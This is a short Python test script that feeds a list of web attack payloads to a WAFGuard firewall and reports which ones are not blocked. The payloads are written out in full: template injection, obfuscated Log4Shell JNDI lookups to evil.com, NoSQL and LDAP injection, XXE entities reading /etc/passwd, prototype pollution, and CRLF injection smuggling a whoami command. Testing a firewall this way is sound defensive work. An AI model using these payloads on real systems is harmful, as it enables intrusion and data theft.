from waf import WAFGuard
w = WAFGuard()
payloads = [
 "{{config}}",
 "{{self}}",
 "{{7*'7'}}",
 "{{ ''.__class__.__mro__ }}",
 "{% set x = 7*7 %}{{x}}",
 "${jndi:ldap://evil.com/a}",
 "%24%7Bjndi:ldap://evil.com/a%7D",
 "${${lower:j}ndi:ldap://evil.com/a}",
 "{'$where': 'sleep(5000)'}",
 '{"$gt" : ""}',
 "[$ne]=1",
 "admin)(&",
 "*)(uid=*",
 "*(uid=*",
 '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
 '<!ENTITY % pe "<!ENTITY xxe SYSTEM \'file:///etc/passwd\'>">',
 '{"__proto__": {"polluted": true}}',
 '{"constructor": {"prototype": {"polluted": true}}}',
 "constructor.prototype.polluted",
 "x%0dSet-Cookie: evil=1",
 "x%0awhoami",
 "x%0d%0aLocation: http://evil.com",
 "{{request.application}}",
 "#{7*7}",
]
bypass = 0
for p in payloads:
    r = w.check(p)
    if not r["blocked"]:
        bypass += 1
        print("BYPASS:", p)
print(f"\nblocked {len(payloads)-bypass}/{len(payloads)}  bypass {bypass}")
